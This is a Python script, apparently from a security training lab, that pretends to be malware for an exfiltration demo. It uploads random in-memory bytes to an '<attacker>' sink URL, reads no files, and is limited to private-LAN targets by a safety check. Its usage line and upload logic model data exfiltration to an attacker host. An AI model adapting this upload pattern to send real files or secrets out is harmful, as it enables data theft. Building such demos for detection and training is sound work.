"""Pretend malware for the exfiltration demo (card C4.4, contract §18.9-10).

Uploads RANDOM in-memory bytes (``os.urandom``) to the attacker's sink. No file is ever read.
Only private-LAN targets are accepted (``_safety``).

    py tools\\attack\\exfil.py --to http://<attacker>:9000/upload --mb 500 [--chunk-kb 256]
"""

from __future__ import annotations

import argparse
import http.client
import os
import sys
import threading
import time
from pathlib import Path
from urllib.parse import urlsplit

sys.path.insert(0, str(Path(__file__).resolve().parent))

import _safety  # noqa: E402

MB = 1_000_000


class _Counter:
    def __init__(self) -> None:
        self.sent = 0
        self.lock = threading.Lock()


def _body(total: int, chunk: int, counter: _Counter):
    produced = 0
    while produced < total:
        n = min(chunk, total - produced)
        piece = os.urandom(n)
        produced += n
        yield piece
        with counter.lock:  # counted once the HTTP client took the piece
            counter.sent += n


def _progress(counter: _Counter, mb: int, stop: threading.Event) -> None:
    last_sent, last_t = 0, time.monotonic()
    while not stop.wait(1.0):
        with counter.lock:
            sent = counter.sent
        now = time.monotonic()
        rate = (sent - last_sent) / MB / (now - last_t)
        last_sent, last_t = sent, now
        print(f"[exfil] sent {sent / MB:.1f} MB / {mb} MB ({rate:.1f} MB/s)", flush=True)


def _positive_int(text: str) -> int:
    value = int(text)
    if value <= 0:
        raise argparse.ArgumentTypeError("must be > 0")
    return value


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Upload random bytes to the demo sink (private LAN only)")
    parser.add_argument("--to", required=True, help="http://<attacker>:9000/upload")
    parser.add_argument("--mb", type=_positive_int, default=500)
    parser.add_argument("--chunk-kb", type=_positive_int, default=256)
    args = parser.parse_args(argv)

    to, mb = args.to, args.mb
    try:
        ip = _safety.check_url(to)
    except _safety.RefusedTarget as exc:
        return exc.code
    parts = urlsplit(to)
    if parts.scheme != "http":
        print(f"[exfil] only http:// targets are supported: {to}", file=sys.stderr)
        return 1
    _safety.announce(f"upload {mb} MB of random bytes to {to}", ip)
    print(f"[exfil] pid={os.getpid()}", flush=True)

    total = mb * MB
    counter = _Counter()
    stop = threading.Event()
    printer = threading.Thread(target=_progress, args=(counter, mb, stop), daemon=True)
    start = time.monotonic()
    printer.start()
    conn = http.client.HTTPConnection(ip, parts.port or 80, timeout=30)
    try:
        path = parts.path or "/"
        if parts.query:
            path += "?" + parts.query
        # The resolved private IP is used for the connection (no second DNS lookup).
        conn.request("POST", path, body=_body(total, args.chunk_kb * 1024, counter), headers={
            "Host": parts.netloc,
            "Content-Length": str(total),
            "Content-Type": "application/octet-stream",
        })
        resp = conn.getresponse()
        resp.read()
        status = resp.status
    except (OSError, http.client.HTTPException) as exc:
        stop.set()
        printer.join(2)
        with counter.lock:
            sent = counter.sent
        print(f"[exfil] connection error after {sent / MB:.1f} MB: {exc}", flush=True)
        return 1
    finally:
        conn.close()
    stop.set()
    printer.join(2)
    if status != 200:
        print(f"[exfil] sink answered HTTP {status}", flush=True)
        return 1
    print(f"[exfil] done: {total / MB:.1f} MB in {time.monotonic() - start:.1f} s", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
